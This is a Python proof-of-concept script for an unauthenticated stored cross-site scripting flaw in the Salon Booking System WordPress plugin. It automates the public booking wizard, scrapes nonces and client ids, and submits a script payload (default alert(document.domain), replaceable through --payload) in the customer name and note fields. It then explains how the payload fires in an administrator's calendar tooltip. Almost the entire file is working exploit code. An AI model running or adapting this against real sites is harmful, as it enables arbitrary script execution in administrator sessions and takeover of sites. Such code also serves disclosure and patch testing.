#!/usr/bin/env python3
"""
poc.py - Unauthenticated Stored XSS in Salon Booking System <= 10.31.17

Submits a public booking containing an HTML-entity-encoded XSS payload in the
customer's first name and note. When an admin/staff member opens the booking
tooltip in Salon -> Calendar, the payload is inserted with innerHTML and the
JavaScript executes in the admin session.

Usage:
    python3 poc.py --url=http://target/booking/
    python3 poc.py --url=http://target/?page_id=6 --payload='&lt;svg/onload=alert(1)&gt;'

Only the Python standard library is required.
"""

import argparse
import json
import random
import re
import ssl
import string
import sys
import time
from html import unescape
from http.cookiejar import CookieJar
from urllib.parse import urlencode
from urllib.request import (
    HTTPCookieProcessor,
    HTTPSHandler,
    Request,
    build_opener,
)

DEFAULT_PAYLOAD = "&lt;img src=x onerror=alert(document.domain)&gt;"
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/125.0.0.0 Safari/537.36"
)

INPUT_RE = re.compile(r"<input\b[^>]*>", re.I)
ATTR_RE = re.compile(
    r"""([a-zA-Z_:][-a-zA-Z0-9_:.]*)\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s"'=<>`]+))"""
)
SALON_CFG_RE = re.compile(r"var\s+salon\s*=\s*(\{.*?\})\s*;", re.S)


def attr_map(tag):
    return {
        m.group(1).lower(): unescape(m.group(2) or m.group(3) or m.group(4) or "")
        for m in ATTR_RE.finditer(tag)
    }


def hidden_fields(html):
    """Return {name: value} for every hidden input in the document."""
    fields = {}
    for tag in INPUT_RE.findall(html):
        attrs = attr_map(tag)
        if attrs.get("type", "").lower() == "hidden" and attrs.get("name"):
            fields[attrs["name"]] = attrs.get("value", "")
    return fields


def radio_value(html, name):
    """Return the checked value for a radio group, else the first value."""
    first = None
    for tag in INPUT_RE.findall(html):
        attrs = attr_map(tag)
        if attrs.get("type", "").lower() == "radio" and attrs.get("name") == name:
            if first is None:
                first = attrs.get("value", "")
            if "checked" in attrs:
                return attrs.get("value", "")
    return first


def salon_config(html):
    """Extract the `var salon = {...};` JS object (valid JSON in this plugin)."""
    m = SALON_CFG_RE.search(html)
    if not m:
        return {}
    try:
        return json.loads(m.group(1))
    except json.JSONDecodeError:
        return {}


def ajax_json(text):
    """Parse an admin-ajax JSON response and return its content HTML."""
    try:
        obj = json.loads(text)
    except json.JSONDecodeError:
        snippet = text.strip().replace("\n", " ")[:300]
        raise RuntimeError("Unexpected non-JSON response from admin-ajax: " + snippet)
    if obj.get("success") is False:
        raise RuntimeError("Server rejected the step: " + json.dumps(obj)[:500])
    return obj.get("content", ""), obj


class Client:
    def __init__(self, timeout=30, insecure=False):
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        self.opener = build_opener(
            HTTPCookieProcessor(CookieJar()), HTTPSHandler(context=ctx)
        )
        self.timeout = timeout

    def open(self, url, data=None):
        body = None
        if data is not None:
            body = urlencode(data).encode("utf-8")
        req = Request(url, data=body)
        req.add_header("User-Agent", UA)
        req.add_header("Accept", "text/html,application/json;q=0.9,*/*;q=0.8")
        if body is not None:
            req.add_header("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")
            req.add_header("X-Requested-With", "XMLHttpRequest")
        with self.opener.open(req, timeout=self.timeout) as resp:
            raw = resp.read()
            charset = resp.headers.get_content_charset() or "utf-8"
            return resp.status, raw.decode(charset, "replace")

    def get(self, url):
        return self.open(url)

    def post(self, url, data):
        return self.open(url, data)


def step_payload(hidden, step, submit_name, extra=None):
    """Build the common admin-ajax body for one wizard step."""
    body = {
        "sln_client_id": hidden.get("sln_client_id", ""),
        "action": hidden.get("action", "salon"),
        "method": hidden.get("method", "salonStep"),
        "security": hidden.get("security", ""),
        "lang": hidden.get("lang", "en"),
        "sln_step_page": step,
        submit_name: "next",
    }
    if extra:
        body.update(extra)
    return body


def main():
    ap = argparse.ArgumentParser(
        description="Unauthenticated stored XSS PoC for Salon Booking System <= 10.31.17"
    )
    ap.add_argument("--url", required=True, help="Public booking page URL")
    ap.add_argument("--payload", default=DEFAULT_PAYLOAD,
                    help="Entity-encoded XSS payload (default: %(default)s)")
    ap.add_argument("--timeout", type=int, default=30, help="HTTP timeout in seconds")
    ap.add_argument("--insecure", action="store_true", help="Do not verify TLS certificates")
    args = ap.parse_args()

    client = Client(timeout=args.timeout, insecure=args.insecure)
    payload = args.payload
    rand = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
    email = "poc.%d.%s@example.com" % (int(time.time()), rand)

    print("[*] Target : %s" % args.url)
    print("[*] Payload: %s" % payload)

    # ---------------------------------------------------------------- step 1
    status, html = client.get(args.url)
    print("[*] GET booking page: HTTP %s" % status)

    cfg = salon_config(html)
    hidden = hidden_fields(html)
    ajax_url = cfg.get("ajax_url")
    if not ajax_url:
        raise RuntimeError("Could not find the plugin AJAX URL. Is this a Salon booking page?")
    nonce = hidden.get("security") or cfg.get("ajax_nonce", "")
    client_id = hidden.get("sln_client_id") or cfg.get("client_id", "")
    if not client_id:
        raise RuntimeError("Could not find sln_client_id. Is the booking form loaded?")

    # Optional service step (when the page starts at step 1 / multiple services)
    if "salon-step-service" in html:
        svc = radio_value(html, "sln[service]") or ""
        print("[*] Selecting service: %s" % (svc or "first available"))
        data = step_payload(
            dict(hidden, sln_client_id=client_id, security=nonce),
            "service", "submit_service", {"sln[service]": svc},
        )
        status, text = client.post(ajax_url, data)
        html, _ = ajax_json(text)
        hidden = hidden_fields(html)
        print("[*] Service step: HTTP %s" % status)

    # Optional assistant step (step 2/6)
    if "salon-step-attendant" in html:
        attendant = radio_value(html, "sln[attendant]")
        if attendant is None:
            raise RuntimeError("Could not find an assistant radio button.")
        print("[*] Selecting assistant: %s" % (attendant or "any available"))
        data = step_payload(
            dict(hidden, sln_client_id=client_id, security=nonce),
            "attendant", "submit_attendant", {"sln[attendant]": attendant},
        )
        status, text = client.post(ajax_url, data)
        html, _ = ajax_json(text)
        hidden = hidden_fields(html)
        print("[*] Assistant step: HTTP %s" % status)

    # ---------------------------------------------------------------- step 3
    if "salon-step-date" not in html:
        raise RuntimeError("Expected the date/time step. The booking flow may differ on this site.")

    booking_date = hidden.get("sln[date]")
    booking_time = hidden.get("sln[time]")
    if not booking_date or not booking_time:
        raise RuntimeError("Could not read the default date/time from the booking form.")
    print("[*] Booking slot: %s %s" % (booking_date, booking_time))

    data = step_payload(
        hidden, "date", "submit_date",
        {
            "sln[date]": booking_date,
            "sln[time]": booking_time,
            "sln[customer_timezone]": hidden.get("sln[customer_timezone]", "UTC"),
        },
    )
    status, text = client.post(ajax_url, data)
    html, _ = ajax_json(text)
    hidden = hidden_fields(html)
    print("[*] Date step: HTTP %s" % status)

    # ---------------------------------------------------------------- step 4
    if "sln[firstname]" not in html:
        raise RuntimeError("Expected the customer details form.")

    data = step_payload(
        hidden, "details", "submit_details",
        {
            "sln[firstname]": payload,
            "sln[lastname]": "PoC",
            "sln[email]": email,
            "sln[phone]": "08123456789",
            "sln[address]": "PoC Street 1",
            "sln[password]": "PocPassword123!",
            "sln[password_confirm]": "PocPassword123!",
        },
    )
    status, text = client.post(ajax_url, data)
    html, _ = ajax_json(text)
    hidden = hidden_fields(html)
    print("[*] Details step: HTTP %s (%s)" % (status, email))

    # ---------------------------------------------------------------- step 5
    if "sln[note]" not in html:
        raise RuntimeError("Expected the booking summary step.")

    data = step_payload(
        hidden, "summary", "submit_summary",
        {
            "mode": hidden.get("mode", "confirm"),
            "sln[date]": hidden.get("sln[date]", booking_date),
            "sln[time]": hidden.get("sln[time]", booking_time),
            "sln[note]": "PoC " + payload,
            "sln[discount]": "",
            "sln_booking_id": hidden.get("sln_booking_id", ""),
        },
    )
    status, text = client.post(ajax_url, data)
    content, obj = ajax_json(text)
    print("[*] Confirm step: HTTP %s" % status)

    if "sln-step-thankyou" not in content and not obj.get("success"):
        raise RuntimeError("Booking may not have been confirmed. Server said: %s"
                           % json.dumps(obj)[:500])

    print("")
    print("[+] Booking submitted and confirmed with the XSS payload.")
    print("[+] Admin trigger:")
    print("    1. Log in to WordPress as an administrator or staff member.")
    print("    2. Open Salon -> Calendar, switch to Day view, and go to %s." % booking_date)
    print("    3. Click the booking for %s (customer: %s)." % (booking_time, email))
    print("    4. The tooltip renders the payload with innerHTML -> alert(document.domain).")
    print("")
    print("[i] Payloads are stored in _sln_booking_firstname and _sln_booking_note.")


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("[-] Error: %s" % exc, file=sys.stderr)
        sys.exit(1)
